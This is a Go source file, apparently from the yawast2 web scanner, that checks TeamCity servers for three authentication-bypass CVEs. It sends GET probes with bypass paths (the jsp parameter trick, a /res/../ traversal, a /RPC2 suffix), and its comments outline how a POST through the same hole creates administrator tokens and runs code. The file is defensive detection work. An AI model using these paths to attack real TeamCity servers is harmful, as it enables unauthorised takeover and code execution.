package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(TeamCity{}) }

const (
	ruleTeamCityBypass    = "app.teamcity.cve-2024-27198" //nolint:gosec // a rule ID, not a credential
	ruleTeamCityTraversal = "app.teamcity.cve-2024-27199"
	ruleTeamCityRPC2      = "app.teamcity.cve-2023-42793"
)

var teamcityServer = regexp.MustCompile(`<server version="([^"]+)"`)

// TeamCity checks JetBrains TeamCity On-Premises for CVE-2024-27198
// (before 2023.11.4): a page that doesn't exist, asked with
// ?jsp=<path>;.jsp, forwards to that path without authentication, so the
// REST API is open to anyone (creating administrators and access tokens,
// then running builds: code). Exploited widely (CISA KEV).
//
// On TeamCity (its TeamCity-Node-Id header or login page), it asks for
// /app/rest/server (refused without credentials), then for it through a
// missing page's jsp parameter: the server's description (its version)
// served that way is the finding.
//
// And for CVE-2024-27199 (before 2023.11.4 too): a few pages behind the
// login (the diagnostics page, the HTTPS settings) are served without it
// through ../ from a public path. It asks /admin/diagnostic.jsp (refused
// without credentials), then /res/../admin/diagnostic.jsp, sent as
// written: the diagnostics page served is the finding.
//
// And for CVE-2023-42793 (before 2023.05.4): a request whose path ends
// in /RPC2 skips authentication, so anyone creates an administrator's
// access token (POST /app/rest/users/id:1/tokens/RPC2), then runs code.
// It asks /app/rest/users/id:1/tokens (refused), then the same with
// /RPC2 by GET, which creates nothing: the REST API's own answer (405,
// with DELETE and POST allowed) instead of the refusal means the request
// got past authentication.
//
// GET requests only; they read the version and the diagnostics page.
// Validated on 2023.11.3 and 2023.11.4 in test/labs/teamcity.
type TeamCity struct{}

func (TeamCity) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.teamcity",
		Name: "JetBrains TeamCity authentication bypasses (CVE-2024-27198, CVE-2024-27199, CVE-2023-42793)",
		Description: "On TeamCity, asks a missing page for ?jsp=/app/rest/server;.jsp after /app/rest/server is refused: " +
			"the server's description served that way means the REST API is open without credentials. And asks " +
			"/res/../admin/diagnostic.jsp: the diagnostics page served means pages behind the login are open. And asks " +
			"/app/rest/users/id:1/tokens/RPC2: the REST API's answer instead of a refusal means /RPC2 skips authentication. " +
			"GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "teamcity", "java", "auth"},
		Rules:         []string{ruleTeamCityBypass, ruleTeamCityTraversal, ruleTeamCityRPC2},
	}
}

func (TeamCity) Run(ctx context.Context, env *engine.Env) error {
	teamcity := false
	for _, ex := range pages(env) {
		if ex.Response.Header.Get("TeamCity-Node-Id") != "" || bytes.Contains(ex.Body, []byte("TeamCity")) {
			teamcity = true
			break
		}
	}
	if !teamcity {
		return nil
	}
	teamcityJSP(ctx, env)
	teamcityRes(ctx, env)
	teamcityRPC2(ctx, env)
	return nil
}

// teamcityRPC2 asks an administrator's tokens with /RPC2 appended, by GET
// (CVE-2023-42793).
func teamcityRPC2(ctx context.Context, env *engine.Env) {
	tokens := env.Target.ResolveReference(&url.URL{Path: "/app/rest/users/id:1/tokens"}).String()
	direct, err := env.HTTP.Get(ctx, tokens)
	// Refused: 401, or (to a browser) a redirect to sign in.
	if st := direct.Response.StatusCode; err != nil || (st != http.StatusUnauthorized && st != http.StatusForbidden && (st < 300 || st >= 400)) {
		return
	}
	probe := tokens + "/RPC2"
	ex, err := env.HTTP.Get(ctx, probe)
	if err != nil || ex.Response.StatusCode != http.StatusMethodNotAllowed || !strings.Contains(string(ex.Body), "POST") {
		return
	}
	ev := ex.Evidence()
	ev.Payload = "/app/rest/users/id:1/tokens/RPC2"
	ev.Highlight = "POST"
	ev.Related = append(ev.Related, direct.Exchange("Without /RPC2, refused"))
	ev.Data = map[string]string{"shown": "an administrator's token path with /RPC2 appended was answered by the REST API (" +
		ex.Response.Status + ", POST allowed: a POST creates the token) without credentials; without /RPC2 it was refused (" +
		direct.Response.Status + ")"}
	env.Emit(finding.Finding{RuleID: ruleTeamCityRPC2, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: probe, Method: http.MethodGet}, Evidence: ev})
}

// teamcityRes asks the diagnostics page through /res/../ (CVE-2024-27199).
func teamcityRes(ctx context.Context, env *engine.Env) {
	direct, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/admin/diagnostic.jsp"}).String())
	if err != nil || direct.Response.StatusCode == http.StatusOK {
		return // open anyway, or not reachable
	}
	const path = "/res/../admin/diagnostic.jsp"
	req, err := rawRequest(ctx, env, http.MethodGet, path, "")
	if err != nil {
		return
	}
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("diagnosticDetails")) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = path
	ev.Highlight = "diagnosticDetails"
	ev.Data = map[string]string{"shown": "the diagnostics page was served through /res/../; /admin/diagnostic.jsp itself " +
		"was refused (" + direct.Response.Status + ")"}
	u := env.Target.ResolveReference(&url.URL{Path: "/"}).String() + strings.TrimPrefix(path, "/")
	env.Emit(finding.Finding{RuleID: ruleTeamCityTraversal, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet}, Evidence: ev})
}

// teamcityJSP asks the REST API through a missing page's jsp
// (CVE-2024-27198).
func teamcityJSP(ctx context.Context, env *engine.Env) {
	rest := env.Target.ResolveReference(&url.URL{Path: "/app/rest/server"}).String()
	direct, err := env.HTTP.Get(ctx, rest)
	if err != nil || direct.Response.StatusCode == http.StatusOK {
		return // open anyway, or not reachable: not a bypass
	}
	missing := "/yw" + strings.ToLower(inject.Letters(10))
	probe := env.Target.ResolveReference(&url.URL{Path: missing, RawQuery: "jsp=/app/rest/server;.jsp"}).String()
	ex, err := env.HTTP.Get(ctx, probe)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return
	}
	m := teamcityServer.FindSubmatch(ex.Body)
	if m == nil {
		return
	}
	ev := ex.Evidence()
	ev.Payload = missing + "?jsp=/app/rest/server;.jsp"
	ev.Highlight = string(m[0])
	ev.Data = map[string]string{"version": string(m[1]),
		"shown": "the REST API's server description was served through a missing page's jsp parameter; /app/rest/server " +
			"itself was refused (" + direct.Response.Status + ")"}
	env.Emit(finding.Finding{RuleID: ruleTeamCityBypass, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: probe, Method: http.MethodGet, Parameter: "jsp", ParameterIn: "query"},
		Evidence: ev})
}
